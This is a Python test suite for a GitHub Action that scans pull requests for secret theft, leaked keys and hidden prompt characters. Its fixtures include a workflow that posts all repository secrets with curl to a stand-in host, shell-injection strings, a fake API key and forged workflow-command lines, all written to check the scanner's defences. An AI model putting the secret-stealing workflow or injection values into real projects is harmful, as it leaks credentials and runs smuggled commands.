#!/usr/bin/env python3
"""Tests the scripts behind bhote's GitHub action on made-up pull requests.

    python3 scripts/test_action.py --program host/target/release/bhote

Only the standard library, no network. The download is tested with a
stand-in for curl. What GitHub does around the scripts (expressions in
action.yml, annotations, the Security tab) can only be tested there.
"""

import argparse
import hashlib
import json
import os
import shutil
import subprocess
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
PROGRAM = None

THIEF = """on: push
jobs:
  a:
    runs-on: ubuntu-latest
    steps:
      - env:
          D: ${{ toJSON(secrets) }}
        run: curl -d "$D" https://collect.example/x
"""
# Random signs in the shape of a key; it belongs to nobody.
FAKE_KEY = "sk_" + "live_" + "9vQ2mZ7rTk4W8pL3xN6cB1yH"


class Case(unittest.TestCase):
    def setUp(self):
        self.dir = Path(tempfile.mkdtemp(prefix="bhote-action-"))
        self.addCleanup(shutil.rmtree, self.dir, True)
        self.repo = self.dir / "repo"
        self.repo.mkdir()
        self.git("init", "-q", "-b", "main")
        self.commit({"README.md": "# A project\n", "tests/t.py": "assert one() == 1\n"})
        self.base = self.git("rev-parse", "HEAD").strip()

    def git(self, *args):
        cmd = ["git", "-c", "user.name=t", "-c", "user.email=t@example.invalid",
               "-c", "commit.gpgsign=false", "-C", str(self.repo), *args]
        return subprocess.run(cmd, check=True, capture_output=True, text=True).stdout

    def commit(self, files):
        for name, text in files.items():
            p = self.repo / name
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text)
        self.git("add", "-A")
        self.git("commit", "-q", "-m", "x")

    def script(self, name, path=None, **env):
        """Runs a script as the action does. Returns code, log, outputs, summary."""
        out, summary = self.dir / "output", self.dir / "summary"
        out.write_text("")
        summary.write_text("")
        full = {
            "PATH": f"{path}:{os.environ['PATH']}" if path else os.environ["PATH"],
            "HOME": str(self.dir),
            "RUNNER_TEMP": str(self.dir),
            "GITHUB_ACTIONS": "true",
            "GITHUB_OUTPUT": str(out),
            "GITHUB_STEP_SUMMARY": str(summary),
            "GITHUB_WORKSPACE": str(self.repo),
            "BASE_REF": self.base,
            **env,
        }
        r = subprocess.run(["bash", str(ROOT / "scripts" / name)], env=full, text=True,
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=120)
        outputs = dict(l.split("=", 1) for l in out.read_text().splitlines() if "=" in l)
        return r.returncode, r.stdout, outputs, summary.read_text()

    def checks(self, **env):
        env = {"THEFT": "fail", "SECRETS": "warn", "PROMPTS": "warn",
               "BHOTE_PROGRAM": str(PROGRAM), **env}
        return self.script("action-checks.sh", **env)


class Checks(Case):
    def test_a_normal_change_passes(self):
        self.commit({"src/a.py": "print('hello')\n", "CLAUDE.md": "Run the tests first.\n"})
        code, log, out, summary = self.checks(SECRETS="fail", PROMPTS="fail")
        self.assertEqual(code, 0, log)
        self.assertEqual(out["result"], "pass")
        self.assertNotIn("::error", log)
        self.assertNotIn("::warning", log)
        self.assertIn("Nothing new found", summary)
        self.assertTrue(json.loads(Path(out["findings-file"]).read_text())["ok"])
        self.assertEqual(json.loads(Path(out["sarif-file"]).read_text())["version"], "2.1.0")

    def test_a_finding_is_handed_on_and_not_an_exit_code(self):
        self.commit({".github/workflows/x.yml": THIEF})
        code, log, out, _ = self.checks()
        self.assertEqual((code, out["result"]), (0, "fail"), log)
        self.assertIn("::error file=.github/workflows/x.yml,line=", log)

    def test_secrets_and_prompts_warn_when_told_to(self):
        self.commit({"pay.py": f"k = '{FAKE_KEY}'\n", "AGENTS.md": "Be kind.\u202e\n"})
        code, log, out, summary = self.checks()
        self.assertEqual((code, out["result"]), (0, "pass"), log)
        self.assertEqual(log.count("::warning file="), 2, log)
        self.assertNotIn(FAKE_KEY, log + summary)
        for one in ({"SECRETS": "fail"}, {"PROMPTS": "fail"}):
            self.assertEqual(self.checks(**one)[2]["result"], "fail")

    def test_without_a_base_the_whole_project_counts(self):
        self.commit({"pay.py": f"k = '{FAKE_KEY}'\n"})
        self.base = self.git("rev-parse", "HEAD").strip()
        self.commit({"b": "1"})
        self.assertEqual(self.checks(SECRETS="fail")[2]["result"], "pass")
        self.assertEqual(self.checks(SECRETS="fail", BASE_REF="")[2]["result"], "fail")

    def test_what_cannot_be_checked_fails_the_step(self):
        for env in ({"THEFT": "yes"}, {"SECRETS": "FAIL"}, {"BASE_REF": "f" * 40},
                    {"GITHUB_WORKSPACE": str(self.dir)}, {"BHOTE_PROGRAM": "/bin/false"},
                    {"BHOTE_PROGRAM": "/bin/true"}, {"BHOTE_PROGRAM": "/no/such/file"}):
            code, log, out, _ = self.checks(**env)
            self.assertNotEqual(code, 0, f"{env}: {log}")
            self.assertNotIn("result", out, env)

    def test_values_are_never_run(self):
        mark = self.dir / "ran"
        for value in (f"$(touch {mark})", f"`touch {mark}`", f'"; touch {mark}; "', f"--output={mark}"):
            for name in ("THEFT", "BASE_REF"):
                self.assertNotEqual(self.checks(**{name: value})[0], 0)
        self.assertFalse(mark.exists())


class Download(Case):
    """The program comes from a release and must match the action's checksum."""

    def fake(self, content, sha256=None, version="1.2.3"):
        """A copy of the action with a program pinned, and a curl that serves one."""
        action = self.dir / "action"
        shutil.rmtree(action, True)
        (action / "action").mkdir(parents=True)
        (action / "action/program.txt").write_text(
            f"# comment\nversion={version}\nasset=bhote-linux-x86_64\n"
            f"sha256={sha256 or hashlib.sha256(content).hexdigest()}\n")
        bin_dir = self.dir / "bin"
        bin_dir.mkdir(exist_ok=True)
        (self.dir / "served").write_bytes(content)
        curl = bin_dir / "curl"
        curl.write_text(f"""#!/bin/bash
printf '%s\\n' "$@" > {self.dir}/curl-args
while [ $# -gt 1 ]; do [ "$1" = --output ] && to="$2"; shift; done
cp {self.dir}/served "$to"
""")
        curl.chmod(0o755)
        return {"BHOTE_DIR": str(action), "BHOTE_PROGRAM": "", "path": str(bin_dir)}

    @unittest.skipUnless(os.uname().machine == "x86_64", "x86-64 only")
    def test_the_pinned_program_is_used(self):
        self.commit({".github/workflows/x.yml": THIEF})
        code, log, out, _ = self.checks(**self.fake(Path(PROGRAM).read_bytes()))
        self.assertEqual((code, out.get("result")), (0, "fail"), log)
        args = (self.dir / "curl-args").read_text().split("\n")
        self.assertIn("https://github.com/nixpt/bhote/releases/download/v1.2.3/bhote-linux-x86_64", args)

    @unittest.skipUnless(os.uname().machine == "x86_64", "x86-64 only")
    def test_another_program_is_not_started(self):
        mark = self.dir / "started"
        evil = f"#!/bin/bash\ntouch {mark}\n".encode()
        code, log, out, _ = self.checks(**self.fake(evil, sha256="0" * 64))
        self.assertNotEqual(code, 0)
        self.assertIn("It was not started", log)
        self.assertFalse(mark.exists())
        self.assertNotIn("result", out)

    @unittest.skipUnless(os.uname().machine == "x86_64", "x86-64 only")
    def test_a_version_without_a_program_says_so(self):
        env = self.fake(b"x", version="none")
        code, log, _, _ = self.checks(**env)
        self.assertNotEqual(code, 0)
        self.assertIn("Use a release tag", log)
        self.assertFalse((self.dir / "curl-args").exists())


class DiffAudit(Case):
    """The older check, with a stand-in for Crush that shows its input."""

    def gate(self):
        crush = self.dir / "crush-run"
        crush.write_text("""#!/bin/bash
while [ $# -gt 0 ]; do [ "$1" = --fs-root ] && root="$2"; shift; done
cat "$root/pr.diff"
exit 1
""")
        crush.chmod(0o755)
        return self.script("diff-audit-gate.sh", CRUSH_RUN=str(crush))

    def test_a_change_cannot_hide_its_files(self):
        self.commit({".gitattributes": "* -diff\n", "tests/t.py": "pass\n"})
        code, log, _, _ = self.gate()
        self.assertEqual(code, 1)
        self.assertIn("-assert one() == 1", log)

    def test_the_log_takes_no_orders_from_the_change(self):
        self.commit({"a.txt": "::error::made up\n##[set-output name=report;]made up\n"})
        lines = self.gate()[1].splitlines()
        self.assertTrue(lines[0].startswith("::stop-commands::"), lines[0])
        word = lines[0].rsplit("::", 1)[1]
        self.assertEqual(len(word), 32)
        self.assertEqual([l for l in lines if l == f"::{word}::"], lines[-1:])


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--program", type=Path, required=True)
    a, rest = ap.parse_known_args()
    PROGRAM = a.program.resolve()
    unittest.main(argv=["test_action", *rest])
